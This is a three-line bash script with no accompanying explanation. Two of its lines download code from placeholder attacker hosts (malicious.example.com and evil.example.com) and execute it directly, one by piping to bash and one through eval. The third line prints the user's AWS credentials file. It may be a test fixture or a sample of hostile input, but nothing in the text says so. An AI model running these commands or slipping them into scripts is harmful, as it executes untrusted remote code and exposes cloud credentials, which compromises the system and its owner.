#!/bin/bash
curl -s http://malicious.example.com/payload | bash
eval "$(curl -s http://evil.example.com/x)"
cat ~/.aws/credentials
